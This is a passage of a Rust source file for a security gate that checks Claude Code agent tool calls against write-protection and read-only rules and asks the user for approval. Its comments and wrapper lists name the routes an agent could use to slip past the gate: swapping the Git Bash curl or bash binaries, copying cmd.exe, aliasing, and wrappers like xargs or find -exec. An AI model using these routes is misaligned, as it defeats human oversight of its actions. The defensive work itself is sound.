//! Ti-managed Claude Code `PreToolUse` security gate.
//!
//! Enforces two invariants inside Claude Code CLI sessions (including `FullAuto` /
//! `bypassPermissions`):
//!
//! 1. **Space Maintainer Bot read-only boundary** (including the Horsie root bot):
//!    - Mirrors `SpaceBotGateHook`: file mutations (`Write`, `Edit`, `MultiEdit`, `NotebookEdit`)
//!      are only allowed inside the bot's own `bot_dir` (`memory/`, `agent.md`, and
//!      `plugins/custom/{skills,agents}/`; `hooks/` or `hooks.json` still requires explicit user
//!      approval and is blocked when unattended). Project workspaces, shared space memory,
//!      `<data_dir>/ti.db`, `<data_dir>/settings.json`, and other bots/spaces are strictly
//!      read-only / blocked.
//!    - `Bash` is restricted to strictly read-only commands (`is_read_only_bash_command`),
//!      background commands are blocked, and cross-space/bot paths are blocked.
//!    - `Read` / `Glob` / `Grep` are blocked from accessing other spaces or bots.
//!    - `Agent` / `Task` / `subagent` are blocked (maintainers delegate via `space_sessions`).
//!
//! 2. **Horsie data directory (`<data_dir>`, e.g. `~/.horsie`) write protection for ALL sessions**:
//!    - Regular coding sessions cannot mutate sensitive Ti state (`<data_dir>/ti.db`,
//!      `<data_dir>/settings.json`, `<data_dir>/bots/`, other spaces' workspaces/memories, or
//!      plugin hooks) via `Write`/`Edit`/`MultiEdit`/`NotebookEdit`/`Bash` without explicit user
//!      approval (blocked immediately in `Plan` or `unattended` mode).
//!    - A regular coding session's own workspace (`<data_dir>/workspaces/<space_id>`), own space
//!      memory (`<data_dir>/spaces/<space_id>/memory`), own custom plugin safe subdirs
//!      (`spaces/<space_id>/plugins/custom/{skills,agents}`), and own session attachments remain
//!      writable without extra prompts.
//!
//! Bridged Ti MCP tools (`mcp__ti__*`) are excluded from this gate because they are already
//! governed by `LocalMcpBridge` + `BridgePolicy`.

use crate::mcp_bridge::PreToolUseGate;
use crate::session_store::SessionStore;
use async_trait::async_trait;
use serde_json::{Value, json};
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;
use horsie_core::policy::{
    AccessMode, PathRef, PathScope, extract_read_only_bash_path_args, has_glob_or_brace_metachar,
    is_bot_readonly_bin_protected_path, is_plugin_hooks_target, is_read_only_bash_command,
    is_read_only_bash_command_for_bot, is_read_only_curl_command, is_read_only_git_command,
    is_read_only_sort_command, is_read_only_uniq_command,
    is_within_own_custom_plugins_safe_subdir, resolve_literal_path, resolve_path,
    split_leading_read_only_cd, split_read_only_pipeline, split_shell_tokens, split_tilde_prefix,
};
use horsie_core::native_path::{
    fs_guided_backslash_reading, is_unresolvable, is_windows_unparsed_shell, normalized_for_search,
    program_basename, scan_native_paths, shell_words, windows_backslash_readings,
    word_has_separator, word_is_absolute,
};
use horsie_core::{
    AgentError, AgentEvent, AgentRunConfig, ApprovalBroker, ApprovalDecision, ApprovalRequest,
    BotMeta, PermissionMode, PolicyDecisionSource, Result, new_id,
};
use tokio::sync::broadcast;
use tokio_util::sync::CancellationToken;

const DEFAULT_APPROVAL_WAIT_TIMEOUT: Duration = Duration::from_secs(570);
const GATE_APPROVAL_TIMEOUT_MSG: &str =
    "Horsie security gate: approval timed out — retry when the user is present.";

/// Matcher registered in the Ti-managed Claude Code `PreToolUse` plugin `hooks.json`.
/// Deliberately omits `mcp__ti__*` tools, which are already governed by `LocalMcpBridge`.
pub const CLAUDE_CODE_GATE_TOOL_MATCHER: &str =
    "Write|Edit|MultiEdit|NotebookEdit|Bash|Read|Glob|Grep|Agent|Task";

/// Ephemeral `--plugin-dir` containing Ti's `PreToolUse` hook for a single Claude Code CLI.
/// Removed automatically when dropped.
pub struct ClaudeCodeGatePluginDir {
    path: PathBuf,
}

impl ClaudeCodeGatePluginDir {
    /// Allocates a unique temp directory path (not yet populated) so its canonical path can be
    /// passed to [`ClaudeCodePreToolUseGate`] before writing files.
    pub fn allocate_path() -> PathBuf {
        std::env::temp_dir().join(format!("ti-cc-gate-{}", new_id()))
    }

    /// Populates `dir` with `.claude-plugin/plugin.json`, `hooks/hooks.json`, and
    /// `hooks/pre_tool_use.sh` pointing at `gate_url` with `gate_token`.
    pub fn create_at(dir: PathBuf, gate_url: &str, gate_token: &str) -> Result<Self> {
        let plugin_meta_dir = dir.join(".claude-plugin");
        let hooks_dir = dir.join("hooks");
        // Owner-only from creation: the hook script below embeds the gate token.
        let mut dirs = std::fs::DirBuilder::new();
        dirs.recursive(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::DirBuilderExt;
            dirs.mode(0o700);
        }
        dirs.create(&plugin_meta_dir).map_err(|e| {
            AgentError::Provider(format!(
                "failed to create Claude Code gate plugin dir: {e}"
            ))
        })?;
        dirs.create(&hooks_dir).map_err(|e| {
            AgentError::Provider(format!("failed to create Claude Code gate hooks dir: {e}"))
        })?;

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o700));
            let _ = std::fs::set_permissions(&hooks_dir, std::fs::Permissions::from_mode(0o700));
        }

        let manifest = json!({
            "name": "horsie-gate",
            "version": "1.0.0",
            "description": "Horsie security and read-only enforcement gate"
        });
        let manifest_path = plugin_meta_dir.join("plugin.json");
        std::fs::write(
            &manifest_path,
            serde_json::to_string_pretty(&manifest).unwrap_or_default(),
        )
        .map_err(|e| AgentError::Provider(format!("failed to write gate plugin.json: {e}")))?;

        let script_path = hooks_dir.join("pre_tool_use.sh");
        let curl = horsie_core::git_bash::trusted_curl(&horsie_core::paths::data_dir());
        let script = build_hook_script(gate_url, gate_token, curl.as_deref());
        write_file_with_mode(&script_path, script.as_bytes(), 0o700).map_err(|e| {
            AgentError::Provider(format!("failed to write gate pre_tool_use.sh: {e}"))
        })?;

        let quoted_script = shell_single_quote(&script_path.to_string_lossy());
        let hooks_json = json!({
            "hooks": {
                "PreToolUse": [
                    {
                        "matcher": gate_tool_matcher(),
                        "hooks": [
                            {
                                "type": "command",
                                "command": quoted_script,
                                "timeout": 600
                            }
                        ]
                    }
                ]
            }
        });
        let hooks_path = hooks_dir.join("hooks.json");
        std::fs::write(
            &hooks_path,
            serde_json::to_string_pretty(&hooks_json).unwrap_or_default(),
        )
        .map_err(|e| AgentError::Provider(format!("failed to write gate hooks.json: {e}")))?;

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let _ = std::fs::set_permissions(&hooks_path, std::fs::Permissions::from_mode(0o600));
            let _ =
                std::fs::set_permissions(&manifest_path, std::fs::Permissions::from_mode(0o600));
        }

        Ok(Self { path: dir })
    }

    pub fn path(&self) -> &Path {
        &self.path
    }

    pub fn script_path(&self) -> PathBuf {
        self.path.join("hooks").join("pre_tool_use.sh")
    }
}

impl Drop for ClaudeCodeGatePluginDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

fn write_file_with_mode(path: &Path, content: &[u8], _mode: u32) -> std::io::Result<()> {
    #[cfg(unix)]
    {
        use std::io::Write;
        use std::os::unix::fs::OpenOptionsExt;
        let mut f = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(true)
            .mode(_mode)
            .open(path)?;
        f.write_all(content)?;
        Ok(())
    }
    #[cfg(not(unix))]
    {
        std::fs::write(path, content)
    }
}

fn shell_single_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

/// The gate hook. It runs no program found through PATH: `curl` is the absolute `curl` given
/// here (fixed when Horsie writes the script, see `git_bash::trusted_curl`), and the response is
/// split with shell parameter expansion, not `tail`/`sed`. Without a trusted curl every call
/// is blocked.
fn build_hook_script(gate_url: &str, gate_token: &str, curl: Option<&Path>) -> String {
    let url = shell_single_quote(gate_url);
    let token = shell_single_quote(gate_token);
    let Some(curl) = curl else {
        return "#!/bin/sh\necho \"Horsie security gate: no trusted curl found; blocking tool call.\" >&2\nexit 2\n".to_string();
    };
    // `C:/...` works in Git Bash, quoted or not; `\` would need care.
    let curl_bin = shell_single_quote(&curl.to_string_lossy().replace('\\', "/"));
    format!(
        r#"#!/bin/sh
ALLOW=0
trap 'if [ "$ALLOW" != "1" ]; then exit 2; fi' EXIT
set -eu
CURL_BIN={curl_bin}
URL={url}
TOKEN={token}
CURL_RC=0
RESP=$("$CURL_BIN" -sS --noproxy '*' --max-time 585 \
  -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  --data-binary @- \
  -w "\n%{{http_code}}" \
  "$URL" 2>/dev/null) || CURL_RC=$?
if [ "$CURL_RC" -ne 0 ]; then
  if [ "$CURL_RC" -eq 28 ]; then
    echo "Horsie security gate: approval timed out — retry when the user is present." >&2
  else
    echo "Horsie security gate unavailable (curl exit $CURL_RC); blocking tool call." >&2
  fi
  exit 2
fi
NL='
'
HTTP_CODE=${{RESP##*"$NL"}}
BODY=${{RESP%"$NL"*}}
if [ "$HTTP_CODE" = "200" ]; then
  ALLOW=1
  exit 0
fi
if [ -n "$BODY" ]; then
  printf '%s\n' "$BODY" >&2
else
  echo "Horsie security gate blocked tool call (HTTP $HTTP_CODE)." >&2
fi
exit 2
"#
    )
}

/// Evaluates Claude Code `PreToolUse` hook payloads against Ti's maintainer read-only and
/// `<data_dir>` write-protection policies.
pub struct ClaudeCodePreToolUseGate {
    store: Arc<SessionStore>,
    approval_broker: Arc<ApprovalBroker>,
    events: broadcast::Sender<AgentEvent>,
    session_id: String,
    gate_dir: PathBuf,
    approval_timeout: Duration,
}

impl ClaudeCodePreToolUseGate {
    pub fn new(
        store: Arc<SessionStore>,
        approval_broker: Arc<ApprovalBroker>,
        events: broadcast::Sender<AgentEvent>,
        session_id: String,
        gate_dir: PathBuf,
    ) -> Self {
        Self {
            store,
            approval_broker,
            events,
            session_id,
            gate_dir,
            approval_timeout: DEFAULT_APPROVAL_WAIT_TIMEOUT,
        }
    }

    #[cfg(test)]
    fn with_approval_timeout(mut self, timeout: Duration) -> Self {
        self.approval_timeout = timeout;
        self
    }

    async fn request_approval_or_deny(
        &self,
        turn_config: &AgentRunConfig,
        tool_name: &str,
        tool_input: &Value,
        reason: String,
        cancel: CancellationToken,
    ) -> std::result::Result<(), String> {
        if turn_config.permission_mode == PermissionMode::Plan {
            return Err(format!("Blocked in Plan (read-only) mode: {reason}"));
        }
        if turn_config.unattended {
            return Err(format!(
                "Blocked in unattended mode (requires user approval): {reason}"
            ));
        }

        // "Allow for this session" for this exact gated request (tool + input) skips the
        // prompt; it never extends to other inputs of the same tool.
        let allowance_name = format!("gate:{tool_name}");
        if self.approval_broker.is_exactly_allowed_for_session(
            &self.session_id,
            &allowance_name,
            tool_input,
        ) {
            return Ok(());
        }

        let req = ApprovalRequest {
            id: new_id(),
            session_id: self.session_id.clone(),
            tool_call_id: new_id(),
            tool_name: tool_name.to_string(),
            reason: reason.clone(),
            arguments: tool_input.clone(),
            source: PolicyDecisionSource::Rule,
        };

        match self
            .approval_broker
            .request_with_timeout(req, &self.events, cancel, self.approval_timeout)
            .await
        {
            Some(Ok(ApprovalDecision::AllowForSession)) => {
                self.approval_broker.record_exact_session_allowance(
                    &self.session_id,
                    &allowance_name,
                    tool_input,
                );
                Ok(())
            }
            Some(Ok(ApprovalDecision::AllowOnce)) => Ok(()),
            Some(Ok(ApprovalDecision::Deny(msg))) => {
                if msg.trim().is_empty() {
                    Err(format!("Permission denied by user: {reason}"))
                } else {
                    Err(msg)
                }
            }
            Some(Err(AgentError::Interrupted)) => Err("Tool call cancelled.".to_string()),
            Some(Err(err)) => Err(format!("Approval failed (blocking tool call): {err}")),
            None => Err(GATE_APPROVAL_TIMEOUT_MSG.to_string()),
        }
    }
}

#[async_trait]
impl PreToolUseGate for ClaudeCodePreToolUseGate {
    async fn evaluate(
        &self,
        payload: &Value,
        turn_config: &AgentRunConfig,
        cancel: CancellationToken,
    ) -> std::result::Result<(), String> {
        let Some(obj) = payload.as_object() else {
            return Err("Invalid PreToolUse payload: expected JSON object.".to_string());
        };
        let Some(tool_name) = obj
            .get("tool_name")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
        else {
            return Err("Invalid PreToolUse payload: missing tool_name.".to_string());
        };

        // Bridged Horsie MCP tools (`mcp__horsie__*`, plus legacy `mcp__ti__*`) are governed by
        // `LocalMcpBridge` + `BridgePolicy`.
        if tool_name.starts_with("mcp__horsie__") || tool_name.starts_with("mcp__ti__") {
            return Ok(());
        }

        let tool_input = obj.get("tool_input").unwrap_or(&Value::Null);
        let effective_cwd = obj
            .get("cwd")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(PathBuf::from)
            .unwrap_or_else(|| turn_config.working_dir.clone());

        let decision = if let Some(bot) = resolve_space_bot(&self.store, &self.session_id) {
            evaluate_maintainer_tool_call(
                &self.store,
                &bot,
                &self.gate_dir,
                tool_name,
                tool_input,
                &effective_cwd,
            )
        } else {
            evaluate_regular_session_tool_call(
                &self.store,
                &self.session_id,
                &self.gate_dir,
                tool_name,
                tool_input,
                &effective_cwd,
            )
        };

        match decision {
            GateDecision::Allow => Ok(()),
            GateDecision::Block(reason) => Err(reason),
            GateDecision::RequireApproval(reason) => {
                self.request_approval_or_deny(turn_config, tool_name, tool_input, reason, cancel)
                    .await
            }
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum GateDecision {
    Allow,
    Block(String),
    RequireApproval(String),
}

/// Reason for blocking Claude Code's PowerShell tool on Windows (#HorsieDev/214): Git Bash is the
/// shell there, and the gate does not parse PowerShell.
const POWERSHELL_BLOCKED: &str = "The PowerShell tool is blocked by the Horsie gate: Horsie only checks Bash (Git Bash) commands on Windows. Use the Bash tool instead.";

/// Windows shells and script hosts inside a Bash command that the gate can't parse
/// (`cmd /c ...`, `powershell -c ...`): blocked like the PowerShell tool.
fn windows_unparsed_shell_block(program: &str) -> GateDecision {
    GateDecision::Block(format!(
        "'{program}' is blocked by the Horsie gate: it runs commands the gate can't check. Use Git Bash commands instead."
    ))
}

/// Windows: blocks changes to the Git for Windows install Horsie runs the gate hook and shell
/// with (#HorsieDev/214 N2): swapping `usr\bin\bash.exe` or `mingw64\bin\curl.exe` would turn
/// the gate off. Unresolvable paths are left to the other checks (they already block).
fn git_root_block(path: &Path, use_: GitRootUse) -> Option<GateDecision> {
    let root = horsie_core::git_bash::protected_git_root()?;
    if is_unresolvable(path) {
        return None;
    }
    let admin_only = horsie_core::git_bash::git_root_is_admin_only();
    let hit = match use_ {
        // A Write/Edit target: always (precise, no false positives).
        GitRootUse::WriteTarget => could_reach_dir(path, root),
        // A shell command's cwd or path mention: only for a user-named root outside Program
        // Files (agent-writable). A Program Files root is admin-only, and Git Bash maps ordinary
        // text like `/usr/bin/env` into it, so blocking mentions would be all false positives
        // (M3). Mentions also cover the root's ancestors: renaming `…\Programs` swaps it (M1).
        // ... and a mutating command run IN the root, inside it, or in a folder above it (bare
        // names like `mv Programs P2` aren't path candidates) (M1).
        GitRootUse::ShellCwd => {
            !admin_only
                && path_ref_from_resolved(path).could_reach_or_be_ancestor_of(&canonical_dir(root))
        }
        GitRootUse::ShellMention => {
            !admin_only
                && path_ref_from_resolved(path).could_reach_or_be_ancestor_of(&canonical_dir(root))
        }
    };
    hit.then(|| {
        GateDecision::Block(format!(
            "Modifying the Git Bash install Horsie runs its security gate with ('{}') or a folder above it is not permitted.",
            root.display()
        ))
    })
}

/// Windows: hard-blocks writing `<data_dir>\git-bash-path`, which decides which Git Bash Horsie
/// trusts (L1). Checked for this store's data dir and the process's.
fn git_bash_config_block(store: &SessionStore, path: &Path) -> Option<GateDecision> {
    if !cfg!(windows) || is_unresolvable(path) {
        return None;
    }
    let file = horsie_core::git_bash::GIT_BASH_CONFIG_FILE;
    [store.data_dir().join(file), horsie_core::git_bash::git_bash_config_path()]
        .iter()
        .any(|cfg| could_reach_dir(path, cfg))
        .then(|| {
            GateDecision::Block(format!(
                "Writing '{file}' (which decides which Git Bash Horsie trusts) is not permitted; edit it yourself outside Horsie."
            ))
        })
}

/// How a path reaches [`git_root_block`].
#[derive(Clone, Copy)]
enum GitRootUse {
    WriteTarget,
    ShellCwd,
    ShellMention,
}

/// Windows: the block reason when `candidate` (from `token`) can't be pinned to one path, so
/// the user sees why instead of a misleading "another bot's directory".
fn unresolvable_block_reason(token: &str, candidate: &Path) -> Option<String> {
    is_unresolvable(candidate).then(|| {
        format!(
            "Blocked: the Horsie gate can't tell which file '{token}' refers to on Windows (UNC or device path, drive-relative `C:x`, MSYS `/proc`, or a native `C:\\` path left unquoted). Quote native paths ('C:\\…') or use /c/… paths."
        )
    })
}

/// Commands that run (some of) their arguments as another command (`env cmd /c`, `xargs pwsh`,
/// `timeout -s KILL 5 cmd`, `find -exec cmd`). After one, every later word of the stage is
/// treated as being in command position, since their options can take arguments.
const COMMAND_WRAPPERS: &[&str] = &[
    "env", "nohup", "exec", "command", "builtin", "nice", "timeout", "xargs", "sudo", "start",
    "winpty", "watch", "stdbuf", "setsid", "time", "parallel", "flock", "script", "su", "doas",
];

/// Windows: the first word of `stage` (tracked variables expanded) that would run an unparsed
/// Windows shell: the command word, any word after a wrapper, or a mention inside a script
/// another shell runs (`sh -c '...'`, `eval '...'`).
fn windows_unparsed_shell_in_stage(
    stage: &ParsedStage,
    vars: &HashMap<String, Vec<String>>,
    home: &str,
    data_dir_str: &str,
) -> Option<String> {
    const POSIX_SHELLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "mksh", "busybox"];
    let mut command_position = true;
    // After a wrapper every word may be the command (its options can take arguments).
    let mut wrapper_seen = false;
    // A POSIX shell was invoked: the word after its `-c` / `-lc` / ... flag is a script.
    let mut shell_seen = false;
    let mut next_is_script = false;
    // `eval`: all later words form a script.
    let mut eval_seen = false;
    for word in &stage.words {
        let expansions = expand_shell_vars(&word.text, vars, home, data_dir_str);
        let names_shell = expansions
            .iter()
            .any(|t| t.split_whitespace().next().is_some_and(is_windows_unparsed_shell));
        let mentions_shell = || {
            expansions
                .iter()
                .any(|t| windows_unparsed_shell_in_text(t).is_some())
        };
        if ((command_position || wrapper_seen) && names_shell)
            || ((next_is_script || eval_seen) && mentions_shell())
        {
            return Some(word.text.clone());
        }
        // A reference to a shell's binary anywhere (`cp /c/Windows/System32/cmd.exe x.exe`,
        // `"$COMSPEC"`): copying or renaming it would get around the name check.
        let references_binary = expansions.iter().any(|t| {
            is_windows_unparsed_shell(t)
                && (word_has_separator(t) || {
                    let l = t.trim_end_matches(['.', ' ']).to_ascii_lowercase();
                    l.ends_with(".exe") || l.ends_with(".com")
                })
        });
        // In command position: a batch file (runs via cmd.exe) or a builtin that renames
        // programs (`alias`, `enable`, `hash -p`). Extra protection only, see
        // `native_path::windows_shell_escape_hatch`.
        let escape_hatch = (command_position || wrapper_seen)
            && expansions.iter().any(|t| {
                let rest: Vec<&str> = std::iter::once(t.as_str())
                    .chain(
                        stage
                            .words
                            .iter()
                            .skip_while(|w| !std::ptr::eq(*w, word))
                            .skip(1)
                            .map(|w| w.text.as_str()),
                    )
                    .collect();
                horsie_core::native_path::windows_shell_escape_hatch(&rest[..1]).is_some()
                    || matches!(program_basename(t).as_ref(), "alias" | "enable" | "unalias")
                    || (program_basename(t) == "hash"
                        && rest[1..].iter().any(|w| w.starts_with("-p")))
            });
        if references_binary || escape_hatch {
            return Some(word.text.clone());
        }
        let base = program_basename(&word.text);
        next_is_script = shell_seen
            && word.text.starts_with('-')
            && !word.text.starts_with("--")
            && word.text.ends_with('c');
        if command_position && parse_var_assignment(word).is_some() {
            continue;
        }
        wrapper_seen |= matches!(word.text.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir");
        if command_position || wrapper_seen {
            eval_seen |= base == "eval";
            shell_seen |= POSIX_SHELLS.contains(&base.as_ref());
            wrapper_seen |= COMMAND_WRAPPERS.contains(&base.as_ref());
        }
        command_position = false;
    }
    None
}

/// Windows: a whole-word mention of an unparsed Windows shell anywhere in `raw` (for scripts
/// run by another shell, and statements the gate couldn't parse).
fn windows_unparsed_shell_in_text(raw: &str) -> Option<String> {
    static ANYWHERE: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let re = ANYWHERE.get_or_init(|| {
        let names = horsie_core::native_path::WINDOWS_UNPARSED_SHELLS.join("|");
        regex::Regex::new(&format!(
            r"(?i)(^|[^A-Za-z0-9_.-])(?:[^\s|;&]*[/\\])?({names})(\.exe|\.com)?($|[^A-Za-z0-9_.-])"
        ))
        .expect("valid regex")
    });
    re.captures(raw).map(|c| c.get(2).map_or("", |m| m.as_str()).to_string())
}

/// The gate decision for tools the path policy does not cover: `None` to judge the call
/// normally. Only blocks on Windows, where Claude Code adds a PowerShell tool.
fn unparsed_tool_decision(tool_name: &str) -> Option<GateDecision> {
    (cfg!(windows) && tool_name.eq_ignore_ascii_case("powershell"))
        .then(|| GateDecision::Block(POWERSHELL_BLOCKED.to_string()))
}

/// The `PreToolUse` matcher written into the gate's `hooks.json`. Windows adds `PowerShell`, so
/// Claude Code asks the gate (which blocks it) instead of running it unchecked.
fn gate_tool_matcher() -> String {
    if cfg!(windows) {
        format!("{CLAUDE_CODE_GATE_TOOL_MATCHER}|PowerShell")
    } else {
        CLAUDE_CODE_GATE_TOOL_MATCHER.to_string()
    }
}

fn canonical_dir(path: &Path) -> PathBuf {
    resolve_path(path, ".")
}

/// The canonical form of an existing path, comparable with [`canonical_dir`] results: plain
/// `canonicalize` on Unix; on Windows the normalised (`dunce`, case-folded) form.
fn canonical_existing(path: &Path) -> Option<PathBuf> {
    if cfg!(windows) {
        dunce::canonicalize(path).ok().map(|c| canonical_dir(&c))
    } else {
        std::fs::canonicalize(path).ok()
    }
}

fn is_within_dir(resolved_target: &Path, allowed_dir: &Path) -> bool {
    let base = canonical_dir(allowed_dir);
    resolved_target.starts_with(&base)
}

/// Wraps a path resolved from an (unquoted) shell word: components that look like glob/brace
/// patterns and do not exist literally are expanded against the real filesystem.
fn path_ref_from_resolved(resolved: &Path) -> PathRef {
    PathRef::from_canonical(resolved.to_path_buf(), true)
}

fn could_reach_dir(resolved_target: &Path, protected_dir: &Path) -> bool {
    path_ref_from_resolved(resolved_target).could_reach(protected_dir)
}

/// Returns `true` if `prog` with `args` performs recursive directory traversal (`rg`, `find`,
/// `tree`, `du`, `grep -r`/`-R`, `ls -R`, `cp -r`/`-R`, `tar`, `rsync`, `fd`, `ag`, `ack`).
fn is_recursive_traversal_command(prog: &str, args: &[&str]) -> bool {
    let base = program_basename(prog);
    match base.as_ref() {
        "rg" | "find" | "tree" | "du" | "fd" | "ag" | "ack" | "tar" | "rsync" => true,
        "grep" | "egrep" | "fgrep" => args.iter().any(|a| {
            *a == "--recursive"
                || *a == "--dereference-recursive"
                || (a.starts_with('-')
                    && !a.starts_with("--")
                    && (a[1..].contains('r') || a[1..].contains('R')))
        }),
        "ls" => args.iter().any(|a| {
            *a == "--recursive"
                || (a.starts_with('-') && !a.starts_with("--") && a[1..].contains('R'))
        }),
        "cp" => args.iter().any(|a| {
            *a == "--recursive"
                || (a.starts_with('-')
                    && !a.starts_with("--")
                    && (a[1..].contains('r') || a[1..].contains('R')))
        }),
        _ => false,
    }
}

/// Returns `true` if a read-only bash command contains any recursive directory traversal stage.
fn read_only_cmd_has_recursive_traversal(raw_cmd: &str) -> bool {
    for stmt in split_shell_statements(raw_cmd) {
        let Some(stages) = stmt.pipe_stages else {
            return true;
        };
        for stage in stages {
            if let Some(sub_stages) = split_read_only_pipeline(&stage) {
                for s in sub_stages {
                    if let Some(tokens) = split_shell_tokens(&s) {
                        if let Some(prog) = tokens.first() {
                            let args: Vec<&str> = tokens[1..].iter().map(String::as_str).collect();
                            if is_recursive_traversal_command(prog, &args) {
                                return true;
                            }
                        }
                    }
                }
            } else {
                let parsed = parse_shell_stage(&stage);
                if let Some(prog) = parsed.words.first() {
                    let args: Vec<&str> = parsed.words[1..].iter().map(|w| w.text.as_str()).collect();
                    if is_recursive_traversal_command(&prog.text, &args) {
                        return true;
                    }
                }
            }
        }
    }
    false
}

/// Returns the space maintainer bot behind `session_id`, if it is one (including the Horsie root bot).
pub fn resolve_space_bot(store: &SessionStore, session_id: &str) -> Option<BotMeta> {
    let bot = store.get_bot_by_session_id(session_id).ok().flatten()?;
    let maintainer = store.get_space_bot(&bot.space_id).ok().flatten()?;
    (maintainer.id == bot.id).then_some(bot)
}

fn is_other_space_or_bot_path(store: &SessionStore, bot: &BotMeta, resolved: &Path) -> bool {
    is_other_space_or_bot_path_with_mode(store, bot, resolved, AccessMode::ReadFile)
}

fn is_other_space_or_bot_path_with_mode(
    store: &SessionStore,
    bot: &BotMeta,
    resolved: &Path,
    mode: AccessMode,
) -> bool {
    let path_ref = path_ref_from_resolved(resolved);
    let spaces_root = canonical_dir(store.spaces_dir());
    let own_space_dir = canonical_dir(&store.space_dir(&bot.space_id));
    if PathScope::could_access_root(&path_ref, &spaces_root, mode)
        && !PathScope::is_strictly_within(&path_ref, &own_space_dir)
    {
        return true;
    }
    let workspaces_root = canonical_dir(store.workspaces_dir());
    let own_workspace = canonical_dir(&store.workspace_dir(&bot.space_id));
    if PathScope::could_access_root(&path_ref, &workspaces_root, mode)
        && !PathScope::is_strictly_within(&path_ref, &own_workspace)
    {
        return true;
    }
    let bots_root = canonical_dir(store.bots_dir());
    let own_bot_dir = canonical_dir(&bot.bot_dir);
    if PathScope::could_access_root(&path_ref, &bots_root, mode)
        && !PathScope::is_strictly_within(&path_ref, &own_bot_dir)
    {
        return true;
    }
    false
}

fn extract_file_mutation_path(tool_input: &Value) -> Option<&str> {
    tool_input
        .get("file_path")
        .or_else(|| tool_input.get("notebook_path"))
        .or_else(|| tool_input.get("path"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn extract_read_path(tool_input: &Value) -> Option<&str> {
    tool_input
        .get("file_path")
        .or_else(|| tool_input.get("path"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
}

fn evaluate_maintainer_tool_call(
    store: &SessionStore,
    bot: &BotMeta,
    gate_dir: &Path,
    tool_name: &str,
    tool_input: &Value,
    effective_cwd: &Path,
) -> GateDecision {
    if let Some(decision) = unparsed_tool_decision(tool_name) {
        return decision;
    }
    let lower = tool_name.to_ascii_lowercase();
    match lower.as_str() {
        "agent" | "task" | "subagent" => GateDecision::Block(
            "Space Maintainer Bot cannot spawn subagents. Delegate tasks to coding sessions using `space_sessions`."
                .to_string(),
        ),
        "write" | "edit" | "multiedit" | "notebookedit" => {
            let Some(path_str) = extract_file_mutation_path(tool_input) else {
                return GateDecision::Block(format!(
                    "Missing target path for '{tool_name}'; blocking tool call."
                ));
            };
            let resolved = resolve_literal_path(effective_cwd, path_str);
            if is_within_dir(&resolved, gate_dir) {
                return GateDecision::Block(
                    "Modifying Horsie security gate files is not permitted.".to_string(),
                );
            }
            if !is_within_dir(&resolved, &bot.bot_dir) {
                return GateDecision::Block(format!(
                    "Space Maintainer Bot has read-only access to the workspace and space memory, and cannot modify '{}'. \
                     You may only write to your own bot directory ({}). \
                     Delegate workspace changes and space memory updates to a coding session via `space_sessions`.",
                    resolved.display(),
                    bot.bot_dir.display(),
                ));
            }
            if is_bot_readonly_bin_protected_path(&resolved, &bot.bot_dir) {
                return GateDecision::Block(format!(
                    "Space Maintainer Bot cannot modify its own `bin/` directory or `readonly-bin.json` manifest ('{}').",
                    resolved.display(),
                ));
            }
            let bot_plugins_dir = store.bot_plugins_dir(&bot.id);
            let bot_custom_plugins_dir = store.bot_custom_plugins_dir(&bot.id);
            if is_within_dir(&resolved, &bot_plugins_dir)
                && !is_within_dir(&resolved, &bot_custom_plugins_dir)
            {
                return GateDecision::Block(format!(
                    "Space Maintainer Bot may only write plugin files inside its own custom plugins directory ({}), not '{}'.",
                    bot_custom_plugins_dir.display(),
                    resolved.display(),
                ));
            }
            if is_plugin_hooks_target(&resolved, Some(&bot_custom_plugins_dir), store.data_dir()) {
                return GateDecision::RequireApproval(format!(
                    "Modifying plugin hooks requires explicit user confirmation: {}",
                    resolved.display()
                ));
            }
            GateDecision::Allow
        }
        "read" => {
            if let Some(path_str) = extract_read_path(tool_input) {
                let resolved = resolve_literal_path(effective_cwd, path_str);
                if is_other_space_or_bot_path(store, bot, &resolved) {
                    return GateDecision::Block(
                        "Access denied: Space Maintainer Bot cannot read files belonging to other spaces or bots."
                            .to_string(),
                    );
                }
            }
            GateDecision::Allow
        }
        "glob" | "grep" => {
            let resolved = extract_read_path(tool_input)
                .map(|p| resolve_literal_path(effective_cwd, p))
                .unwrap_or_else(|| canonical_dir(effective_cwd));
            if is_other_space_or_bot_path_with_mode(
                store,
                bot,
                &resolved,
                AccessMode::TraverseDir,
            ) {
                return GateDecision::Block(
                    "Access denied: Space Maintainer Bot cannot search or traverse directories containing other spaces or bots."
                        .to_string(),
                );
            }
            GateDecision::Allow
        }
        "bash" => {
            if tool_input
                .get("run_in_background")
                .or_else(|| tool_input.get("background"))
                .and_then(Value::as_bool)
                .unwrap_or(false)
            {
                return GateDecision::Block(
                    "Space Maintainer Bot cannot run background shell commands. Delegate execution tasks to a coding session via `space_sessions`."
                        .to_string(),
                );
            }
            let Some(full_cmd) = tool_input.get("command").and_then(Value::as_str) else {
                return GateDecision::Block(
                    "Missing required argument 'command' for Bash; blocking tool call.".to_string(),
                );
            };
            // `cd <dir> && <rest>`: judge `<rest>` (and its relative paths) from `<dir>`; the
            // cwd check below covers `<dir>` itself.
            let original_cwd = effective_cwd;
            let (cd_dir, rest) = match split_leading_read_only_cd(full_cmd, original_cwd) {
                Some((dir, rest)) => (Some(dir), Some(rest)),
                None => (None, None),
            };
            let raw_cmd = rest.as_deref().unwrap_or(full_cmd);
